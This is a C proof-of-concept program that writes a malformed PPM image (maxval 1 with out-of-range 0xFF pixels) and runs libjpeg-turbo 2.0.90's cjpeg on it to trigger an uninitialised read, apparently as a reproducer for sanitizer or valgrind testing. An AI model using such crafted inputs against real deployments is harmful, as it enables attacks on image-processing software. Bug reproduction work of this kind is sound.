#include <stdio.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef BUILD_DIR
#define BUILD_DIR "/workspace/libjpeg-turbo-2.0.90/build-asan"
#endif

int main(void) {
    const char *ppm_path = "/tmp/u4_uninit.ppm";
    FILE *f = fopen(ppm_path, "wb");
    if (!f) return 1;
    /* P6 PPM with maxval=1 and pixel byte 0xFF (> maxval) -> uninit rescale[] read in 2.0.90 */
    fprintf(f, "P6\n2 2\n1\n");
    unsigned char px[12];
    memset(px, 0xFF, sizeof(px));
    fwrite(px, 1, sizeof(px), f);
    fclose(f);

    char bin[512];
    snprintf(bin, sizeof(bin), "%s/cjpeg-static", BUILD_DIR);
    if (access(bin, X_OK) != 0) snprintf(bin, sizeof(bin), "%s/cjpeg", BUILD_DIR);

    pid_t pid = fork();
    if (pid == 0) {
        char *const args[] = { bin, "-outfile", "/dev/null", (char *)ppm_path, NULL };
        execv(bin, args);
        _exit(127);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    int rc = WIFEXITED(status) ? WEXITSTATUS(status) : 128 + WTERMSIG(status);
    printf("U4 cjpeg exit=%d (run under valgrind --trace-children=yes on plain build)\n", rc);
    return rc;
}
